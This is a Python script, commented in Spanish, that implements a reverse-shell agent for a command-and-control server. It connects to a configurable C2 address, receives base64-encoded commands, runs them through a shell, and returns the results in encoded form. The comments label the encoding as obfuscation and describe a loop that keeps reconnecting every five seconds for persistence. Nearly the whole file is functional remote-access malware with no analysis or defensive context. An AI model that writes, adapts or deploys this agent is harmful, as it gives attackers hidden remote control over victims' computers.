#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import socket
import subprocess
import os
import base64
import time

SERVER_IP = '127.0.0.1' # Cambiar a la IP del Servidor C2
SERVER_PORT = 4444

def x_encode(data):
    return base64.b64encode(data.encode('utf-8')).decode('utf-8')

def x_decode(data):
    return base64.b64decode(data).decode('utf-8')

def main():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((SERVER_IP, SERVER_PORT))

            while True:
                encoded_data = s.recv(8192).decode('utf-8')
                if not encoded_data:
                    break
                
                data = x_decode(encoded_data)
                
                if data[:2] == 'cd':
                    try:
                        os.chdir(data[3:])
                    except FileNotFoundError:
                        pass
                
                if data == 'exit':
                    s.close()
                    return # Cierra el agente permanentemente
                    
                if len(data) > 0:
                    cmd = subprocess.Popen(data, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                    output_bytes = cmd.stdout.read() + cmd.stderr.read()
                    output_str = output_bytes.decode('utf-8', errors='replace')
                    
                    # Enviar resultado ofuscado
                    response = output_str + str(os.getcwd()) + '> '
                    s.send(x_encode(response).encode('utf-8'))
                    
        except socket.error:
            # Bucle de persistencia: Si no encuentra el C2, espera 5s y reintenta
            time.sleep(5)
            continue
        finally:
            s.close()

if __name__ == "__main__":
    main()